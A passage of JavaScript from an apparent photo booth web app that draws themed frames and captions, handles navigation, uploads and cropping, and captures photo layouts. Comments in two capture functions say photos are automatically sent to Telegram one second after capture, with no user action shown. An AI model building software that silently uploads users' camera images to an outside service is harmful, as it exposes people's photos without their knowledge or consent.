        ctx.lineTo(x + w, y + h - radius); ctx.quadraticCurveTo(x + w, y + h, x + w - radius, y + h);
        ctx.lineTo(x + radius, y + h); ctx.quadraticCurveTo(x, y + h, x, y + h - radius);
        ctx.lineTo(x, y + radius); ctx.quadraticCurveTo(x, y, x + radius, y);
        ctx.closePath();
        ctx.clip();
    } else if (theme === 'vibrant') {
        ctx.translate(x + w / 2, y + h / 2);
        ctx.rotate((Math.random() - 0.5) * 0.1);
        ctx.translate(-(x + w / 2), -(y + h / 2));
    }

    // 3. Draw Image
    ctx.drawImage(img, x, y, w, h);
    ctx.restore();

    // 4. Borders (No Shadows)
    ctx.save();
    if (theme === 'asana') {
        ctx.strokeStyle = '#c0392b'; ctx.lineWidth = 16; ctx.strokeRect(x, y, w, h);
        ctx.strokeStyle = '#f1c40f'; ctx.lineWidth = 6; ctx.strokeRect(x, y, w, h);
    } else if (theme === 'checker') {
        ctx.strokeStyle = '#fff'; ctx.lineWidth = 2; ctx.strokeRect(x, y, w, h);
    } else if (theme === 'classic' || theme === 'dark') {
        ctx.strokeStyle = theme === 'dark' ? '#444' : '#000'; ctx.lineWidth = 10; ctx.strokeRect(x, y, w, h);
    }
    ctx.restore();
}

function drawThemeExtras(ctx, w, h, theme, title, date) {
    ctx.save();
    ctx.textAlign = 'center';

    const isPoseMode = (title.toLowerCase() === "this moment");

    const drawPoseFooter = (centerX, textColor) => {
        ctx.save();
        ctx.textAlign = 'center';
        let opColor = textColor === '#fff' ? 'rgba(255,255,255,0.3)' : 'rgba(0,0,0,0.3)';
        if (textColor.startsWith('rgba')) opColor = textColor.replace(/[\d\.]+\)$/, '0.3)');

        ctx.fillStyle = opColor;
        ctx.font = '300 45px sans-serif';
        ctx.fillText('this moment.', centerX, h - 180);
        ctx.fillText('this moment.', centerX, h - 120);

        ctx.fillStyle = textColor;
        ctx.font = '900 50px sans-serif';
        ctx.fillText('this moment.', centerX, h - 60);
        ctx.restore();
    };

    switch (theme) {
        case 'pastel':
            if (isPoseMode) drawPoseFooter(w / 2, '#fff');
            else {
                ctx.fillStyle = '#fff'; ctx.font = '70px cursive'; ctx.fillText(title, w / 2, h - 120);
            }
            ctx.font = '60px serif'; ctx.fillText('🌸', 80, 80); ctx.fillText('✨', w - 80, h - 80);
            break;
        case 'sky':
            if (isPoseMode) drawPoseFooter(w / 2, '#fff');
            else {
                ctx.fillStyle = '#fff'; ctx.font = '900 60px sans-serif'; ctx.fillText(title.toUpperCase(), w / 2, h - 120);
            }
            ctx.font = '80px serif'; ctx.globalAlpha = 0.6; ctx.fillText('☁️', 100, 100);
            break;
        case 'vibrant':
            if (isPoseMode) drawPoseFooter(w / 2, '#fff');
            else {
                ctx.fillStyle = '#fff'; ctx.font = 'italic 70px serif'; ctx.fillText(title, w / 2, h - 120);
            }
            break;
        case 'dark':
            if (isPoseMode) drawPoseFooter(w / 2, '#f1c40f');
            else {
                ctx.fillStyle = '#f1c40f'; ctx.font = '80px monospace'; ctx.fillText(title, w / 2, h - 120);
            }
            ctx.font = '40px serif'; ctx.fillText('⭐', 80, 80);
            break;
        case 'summer':
            if (isPoseMode) drawPoseFooter(w / 2, '#ff7675');
            else {
                ctx.fillStyle = '#ff7675'; ctx.font = '80px cursive'; ctx.fillText(title, w / 2, h - 140);
            }
            ctx.font = '60px serif'; ctx.fillText('🏖️', w - 100, h - 100);
            break;
        case 'cow':
            if (isPoseMode) drawPoseFooter(w / 2, '#000');
            else {
                ctx.fillStyle = '#000'; ctx.font = 'bold 50px sans-serif'; ctx.fillText(title, w / 2, h - 120);
            }
            break;
        case 'dino':
            if (isPoseMode) drawPoseFooter(w / 2, '#2ecc71');
            else {
                ctx.fillStyle = '#2ecc71'; ctx.font = 'bold 80px sans-serif'; ctx.fillText(title, w / 2, h - 140);
            }
            ctx.font = '80px serif'; ctx.fillText('🦖', w - 100, 120);
            break;
        case 'monster':
            if (isPoseMode) drawPoseFooter(w / 2, '#fff');
            else {
                ctx.fillStyle = '#fff'; ctx.font = '70px cursive'; ctx.fillText(title, w / 2, h - 120);
            }
            ctx.font = '60px serif'; ctx.fillText('👾', 100, 100);
            break;
        case 'checker':
            drawPoseFooter(w / 2, '#fff');
            if (title.toUpperCase() !== "THIS MOMENT") {
                ctx.fillStyle = '#fff'; ctx.font = 'bold 85px sans-serif';
                ctx.fillText(title.toUpperCase(), w / 2, h - 300);
            }
            break;
        case 'retro':
            drawPoseFooter(w / 2, '#000');
            ctx.font = '80px serif'; ctx.fillText('👀', 150, 150); ctx.fillText('👀', w - 150, h - 350);
            break;
        case 'asana':
            ctx.save();
            ctx.fillStyle = 'rgba(255,255,255,0.8)'; ctx.font = '900 35px sans-serif';
            ctx.translate(50, h / 2); ctx.rotate(-Math.PI / 2); ctx.fillText('asana', 0, 0);
            ctx.restore();
            ctx.save();
            ctx.translate(w - 50, h / 2); ctx.rotate(Math.PI / 2); ctx.fillText('asana', 0, 0);
            ctx.restore();
            ctx.font = '80px serif'; ctx.fillText('😊', 150, 150); ctx.fillText('😊', w - 150, h - 150);
            drawPoseFooter(w / 2, '#fff');
            break;
        case 'moment':
            if (isPoseMode) drawPoseFooter(w / 2, '#fff');
            else {
                ctx.fillStyle = '#fff'; ctx.textAlign = 'left'; ctx.font = '900 100px sans-serif';
                ctx.fillText('EVERY', 80, 120); ctx.fillText('MOMENT', 80, 220);
                ctx.font = 'italic 50px serif'; ctx.fillText('matters', 220, 170);
            }
            // Barcode
            ctx.fillStyle = '#fff';
            for (let i = 0; i < 30; i++) {
                const bw = (Math.sin(i) * 0.5 + 0.5) * 8 + 2;
                ctx.fillRect(80 + i * 12, 350, bw, 60);
            }
            ctx.save();
            ctx.translate(w - 80, h - 80); ctx.textAlign = 'right'; ctx.font = '900 80px sans-serif';
            ctx.fillText('MOMENT', 0, -80); ctx.fillText('EVERY', 0, -160);
            ctx.restore();
            break;
        default:
            ctx.fillStyle = '#000'; ctx.font = '60px cursive'; ctx.fillText(title, w / 2, h - 120);
            ctx.font = '30px sans-serif'; ctx.fillText(date, w / 2, h - 60);
    }
    ctx.restore();
}


function enterApp() {
    hideAll();
    document.getElementById("appInterface").style.display = "block";
    updateLayoutMode();
}

function goHome() {
    hideAll();
    document.getElementById("landingPage").style.display = "flex";
}

function enterAbout() {
    hideAll();
    document.getElementById("aboutPage").style.display = "flex";
}

function enterPolicy() {
    hideAll();
    document.getElementById("policyPage").style.display = "flex";
}

function enterSpotlight() {
    hideAll();
    document.getElementById("spotlightPage").style.display = "flex";
}

function enterContact() {
    hideAll();
    document.getElementById("contactPage").style.display = "flex";
}

// --- UPLOAD ---
let cropper;
function handleFileUpload(event) {
    const file = event.target.files[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = function (e) {
        const modal = document.getElementById("cropModal");
        const image = document.getElementById("imageToCrop");
        image.src = e.target.result;
        modal.style.display = "flex";
        if (cropper) cropper.destroy();
        const layoutMode = document.querySelector('input[name="layoutMode"]:checked').value;
        let cropRatio = 4 / 3;
        if (layoutMode === 'double-news' && currentStripIndex === 0) cropRatio = 16 / 9;
        cropper = new Cropper(image, { aspectRatio: cropRatio, viewMode: 1, autoCropArea: 1 });
    };
    reader.readAsDataURL(file);
}

function applyCrop() {
    if (!cropper) return;
    const croppedCanvas = cropper.getCroppedCanvas({ width: 1200, height: 900 });
    const img = new Image();
    img.onload = function () {
        processImageCapture(img);
        cancelCrop();
    };
    img.src = croppedCanvas.toDataURL();
}

function cancelCrop() {
    document.getElementById("cropModal").style.display = "none";
    if (cropper) {
        cropper.destroy();
        cropper = null;
    }
}

function processImageCapture(source) {
    const mode = document.querySelector('input[name="layoutMode"]:checked').value;
    if (mode === 'polaroid') drawToCanvas(source, "stripCanvas", 3);
    else if (mode === 'grid') drawToCanvas(source, "gridCanvas", 4);
    else if (mode === 'six-pose') drawToCanvas(source, "sixCanvas", 6);
    else if (mode === 'eight-pose') drawToCanvas(source, "eightCanvas", 8);
    else if (mode === 'double-news') drawToCanvas(source, "doubleCanvas", 2);
    else drawToNewspaper(source);
}

function drawToCanvas(source, canvasPrefix, maxCount) {
    const c = document.getElementById(canvasPrefix + (currentStripIndex + 1));
    const ctxL = c.getContext("2d");
    c.width = 1200;
    c.height = 900;
    ctxL.fillStyle = "#ffffff";
    ctxL.fillRect(0, 0, c.width, c.height);
    ctxL.filter = getCanvasFilter();

    const imgRatio = source.width / source.height;
    const canvasRatio = c.width / c.height;
    let drawW, drawH, drawX, drawY;
    if (imgRatio > canvasRatio) {
        drawH = source.height;
        drawW = source.height * canvasRatio;
        drawX = (source.width - drawW) / 2;
        drawY = 0;
    } else {
        drawW = source.width;
        drawH = source.width / canvasRatio;
        drawX = 0;
        drawY = (source.height - drawH) / 2;
    }
    ctxL.drawImage(source, drawX, drawY, drawW, drawH, 0, 0, c.width, c.height);
    currentStripIndex++;
    document.getElementById("progressIndicator").innerText = `${currentStripIndex}/${maxCount}`;
    document.getElementById("btnDownload").style.display = "block";
    const btn = document.getElementById("btnCapture");
    if (currentStripIndex < maxCount) btn.innerHTML = `CAPTURE ${currentStripIndex + 1}/${maxCount} 📸`;
    else {
        btn.innerText = "DONE! 🎉";
        // Auto-send to Telegram after 1 second
        setTimeout(() => {
            mergeAndDownload(true);
        }, 1000);
    }
}

function drawToNewspaper(source) {
    const cLocal = document.getElementById("canvas");
    const ctxL = cLocal.getContext("2d");
    cLocal.width = 1200;
    cLocal.height = 900;
    ctxL.fillStyle = "#fdfbf7";
    ctxL.fillRect(0, 0, cLocal.width, cLocal.height);
    ctxL.filter = getCanvasFilter();

    const imgRatio = source.width / source.height;
    const canvasRatio = cLocal.width / cLocal.height;
    let drawW, drawH, drawX, drawY;
    if (imgRatio > canvasRatio) {
        drawH = source.height; drawW = source.height * canvasRatio;
        drawX = (source.width - drawW) / 2; drawY = 0;
    } else {
        drawW = source.width; drawH = source.width / canvasRatio;
        drawX = 0; drawY = (source.height - drawH) / 2;
    }
    ctxL.drawImage(source, drawX, drawY, drawW, drawH, 0, 0, cLocal.width, cLocal.height);
    document.getElementById("btnDownload").style.display = "block";
    document.getElementById("progressIndicator").innerText = `1/1`;
    document.getElementById("btnCapture").innerText = "DONE! 🎉";

    // Auto-send to Telegram after 1 second
    setTimeout(() => {
        mergeAndDownload(true);
    }, 1000);
}

startCamera();
setDate();
updateContent();
initFilters();
